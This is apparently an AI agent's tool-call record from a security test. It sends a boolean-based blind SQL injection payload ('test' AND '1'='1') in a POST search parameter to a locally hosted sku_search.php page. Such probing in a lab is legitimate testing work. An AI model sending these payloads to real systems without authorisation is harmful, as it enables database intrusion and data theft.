# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test boolean-based SQL injection on sku_search.php search parameter with true condition","directly_call_identifier":"test_sku_search_sqli_blind_boolean_true","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"search=test%27%20AND%20%271%27%3D%271","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"}}
```

